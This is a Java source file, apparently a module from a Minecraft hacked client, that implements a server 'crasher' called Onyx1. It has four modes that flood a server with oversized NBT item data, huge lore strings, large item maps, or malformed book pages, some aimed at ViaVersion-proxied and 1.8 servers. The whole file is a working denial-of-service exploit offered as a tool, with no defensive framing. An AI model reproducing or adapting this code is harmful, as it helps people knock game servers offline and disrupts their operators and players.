package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.Optional;
import net.minecraft.nbt.CompoundTag;
import net.minecraft.nbt.ListTag;
import net.minecraft.nbt.StringTag;
import net.minecraft.network.protocol.game.ServerboundContainerClickPacket;
import net.minecraft.network.protocol.game.ServerboundEditBookPacket;
import net.minecraft.world.inventory.ClickType;
import net.minecraft.world.item.ItemStack;
import net.minecraft.world.item.Items;
import us.whitedev.crashers.Crasher;
import us.whitedev.gui.clickgui.ClickGui;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

public class Onyx1
implements Crasher {
    private static final String METHOD_NAME = "Onyx1";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        String mode = args[3].toLowerCase(Locale.ROOT);
        int size = Integer.parseInt(args[4]);
        this.setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + (ClickGui.IS_VISIBLE ? this.getName() : "******"), true);
        CompoundTag comp = new CompoundTag();
        Int2ObjectOpenHashMap int2objectmap = new Int2ObjectOpenHashMap();
        new Thread(() -> {
            try {
                switch (mode) {
                    case "comp": {
                        CompoundTag finalComp = new CompoundTag();
                        for (int j = 0; j < size; ++j) {
                            comp.put("xynis-viaver-exploit" + j, finalComp);
                        }
                        ItemStack is = new ItemStack(Items.CHERRY_CHEST_BOAT, 1, Optional.of(comp));
                        for (int i = 0; i < packets; ++i) {
                            PacketHelper.send(new ServerboundContainerClickPacket(0, 0, 20, 0, ClickType.PICKUP_ALL, is, int2objectmap));
                        }
                        break;
                    }
                    case "display": {
                        int i;
                        ListTag lore = new ListTag();
                        String longSpam = "X\nY\nN\nI\nS\n\n".repeat(size) + "X\nY\nN\nI\nS\n\n".repeat(size);
                        StringTag loreLine = new StringTag(longSpam);
                        for (int i2 = 0; i2 < 4; ++i2) {
                            lore.add(loreLine);
                        }
                        CompoundTag display = new CompoundTag();
                        display.put("Name", new StringTag(longSpam));
                        display.put("Lore", lore);
                        comp.put("display", display);
                        ItemStack is = new ItemStack(Items.CHERRY_CHEST_BOAT, 1, Optional.of(comp));
                        for (i = 0; i < 10; ++i) {
                            int2objectmap.put(i, is);
                        }
                        for (i = 0; i < packets; ++i) {
                            PacketHelper.send(new ServerboundContainerClickPacket(0, 0, 20, 0, ClickType.PICKUP_ALL, is, int2objectmap, true, false));
                        }
                        break;
                    }
                    case "map": {
                        int i;
                        ItemStack stack = new ItemStack(Items.BEDROCK, 1, Optional.empty());
                        for (i = 0; i < size; ++i) {
                            int2objectmap.put(i, stack);
                        }
                        for (i = 0; i < packets; ++i) {
                            PacketHelper.send(new ServerboundContainerClickPacket(0, 0, 1, 1, ClickType.PICKUP_ALL, stack, int2objectmap, false, true));
                        }
                        break;
                    }
                    case "invalid": {
                        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
                        if (protocol == 47) {
                            int i;
                            ArrayList<String> pages = new ArrayList<String>();
                            String invalidJson = "{text:" + "X\nY\nN\nI\nS\n\n".repeat(size) + "X\nY\nN\nI\nS\n\n".repeat(size) + "}";
                            for (i = 0; i < 100; ++i) {
                                pages.add(invalidJson);
                            }
                            for (i = 0; i < packets; ++i) {
                                PacketHelper.send(new ServerboundEditBookPacket(0, pages, Optional.empty()));
                                Thread.sleep(2000L);
                            }
                            break;
                        }
                        msgHelper.sendMessage("To use " + this.getName() + " you must be using &cVersion 1.8.x&7, and your current protocol is &c" + protocol, true);
                    }
                }
            }
            catch (InterruptedException interruptedException) {
                // empty catch block
            }
        }).start();
        this.setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    @Override
    public String getName() {
        return METHOD_NAME;
    }

    @Override
    public boolean getEnabled() {
        return this.enabled;
    }

    @Override
    public void setEnabled(boolean bool) {
        this.enabled = bool;
    }

    @Override
    public List<OptionUtil> getOptions() {
        return List.of(new OptionUtil("Power", OptionType.INTEGER), new OptionUtil("Mode", OptionType.LIST, new String[]{"Comp", "Display", "Map", "Invalid"}), new OptionUtil("Size", OptionType.INTEGER));
    }

    @Override
    public String getArgsUsage() {
        return "Packets[1], Mode[Map], NBTPower[16000]";
    }

    @Override
    public String getDescription() {
        return "Overflow Warning Spammer [PE/ViaVer Abuser]";
    }
}
